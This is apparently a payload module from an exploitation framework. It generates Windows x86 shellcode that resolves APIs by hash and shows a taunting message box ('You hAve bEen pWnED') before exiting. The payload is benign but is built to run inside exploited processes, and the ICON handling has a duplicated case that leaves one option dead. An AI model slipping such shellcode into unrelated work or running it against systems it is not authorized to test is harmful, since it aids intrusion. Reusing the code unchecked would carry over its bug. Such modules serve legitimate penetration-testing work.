from collections.abc import Sequence

from extension.payload.windows.x86.block_api_x86 import BlockApiX86
from libs.arch import ARCH_X86
from libs.platform import PLATFORM_WINDOWS
from libs.terasm.api import Terasm
from terasploit.module.payload import (
    SINGLE,
    Payload,
)


class TerasploitModule(Payload):
    """Windows x86 Message Box Shellcode."""

    NAME: str = "Windows x86 Spawn Message Box Payload"
    DESCRIPTION: str = "Windows x86 shellcode that spawns message box."
    AUTHOR: Sequence = [
        "corelanc0d3r <peter.ve[at]corelan.be> -> original payload module msf",
        "4steroth - Terasploit module implementation",
    ]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        ["MSF", "modules/payloads/singles/windows/messagebox.rb"],
    ]
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = None
    CACHED_SIZE: int = 247
    ARCH: Sequence = [ARCH_X86]
    PLATFORM: Sequence = [PLATFORM_WINDOWS]
    OPTIONS: Sequence = ["EXITFUNC"]

    def __init__(self) -> None:
        self.blockapi = BlockApiX86()
        self.register_options(
            [
                self.opt(
                    "TITLE",
                    "You hAve bEen pWnED",
                    True,
                    "Messagebox Title (max 255 chars)",
                    self.otype.STRING,
                ),
                self.opt(
                    "TEXT",
                    "Operator is using Terasploit XD",
                    True,
                    "Messagebox Text (max 255 chars)",
                    self.otype.STRING,
                ),
                self.opt(
                    "ICON",
                    "NO",
                    True,
                    "Icon type to use in message box",
                    self.otype.STRING,
                    choices=["NO", "ERROR", "INFORMATION", "WARNING", "QUESTION"],
                ),
            ]
        )

    def generate(self, ctx) -> bytes:
        """Generate Windows x86 shellcode that spawns message box."""
        # This implementation is tested in wine and its working.

        title = Terasm.cstring_asm(ctx.get_option("TITLE"))
        text = Terasm.cstring_asm(ctx.get_option("TEXT"))

        # Since user32 is a db directive in this payload, we will use cstring_asm
        # method to turn it into a proper db directive that terasm can recognize.
        # terasm assembles via the external NASM/LLVM MC toolchain (see libs/terasm/assembler.py)
        user32 = Terasm.cstring_asm("user32.dll")

        opts = {"style": 0x00, "exitfunc": None}
        match ctx.get_option("ICON").upper():
            case "ERROR":
                opts["style"] = 0x10
            case "QUESTION":
                opts["style"] = 0x20
            case "WARNING":
                opts["style"] = 0x30
            case "QUESTION":
                opts["style"] = 0x40

        opts["exitfunc"] = f"""
            push 0
            push {self.blockapi.block_api_hash("kernel32.dll", "ExitProcess")}
            call ebp
        """
        if ctx.get_option("EXITFUNC").upper() == "THREAD":
            opts["exitfunc"] = f"""
            mov ebx, {self.blockapi.block_api_hash("kernel32.dll", "ExitThread")}
            push {self.blockapi.block_api_hash("kernel32.dll", "GetVersion")}
            call ebp
            add esp,0x28
            cmp al,0x6
            jl use_exitthread   ; is older than Vista or Server 2003 R2?
            cmp bl,0xe0         ; check if GetVersion change the hash stored in EBX
            jne use_exitthread
            mov ebx, {self.blockapi.block_api_hash("ntdll.dll", "RtlExitUserThread")}
        use_exitthread:
            push 0
            push ebx
            call ebp
            """
        payload_data = f"""
            cld
            call start
            {self.blockapi.asm_block_api()}
        start:
            pop ebp
            call get_user32
            {user32}
        get_user32:
            push {self.blockapi.block_api_hash("kernel32.dll", "LoadLibraryA")}
            call ebp
            push {opts["style"]}
            call get_title
            {title}
        get_title:
            call get_text
            {text}
        get_text:
            push 0
            push {self.blockapi.block_api_hash("user32.dll", "MessageBoxA")}
            call ebp
            {opts["exitfunc"]}
        """
        return Terasm("x86", 32, "nasm").assemble(payload_data, addr=0x1000)
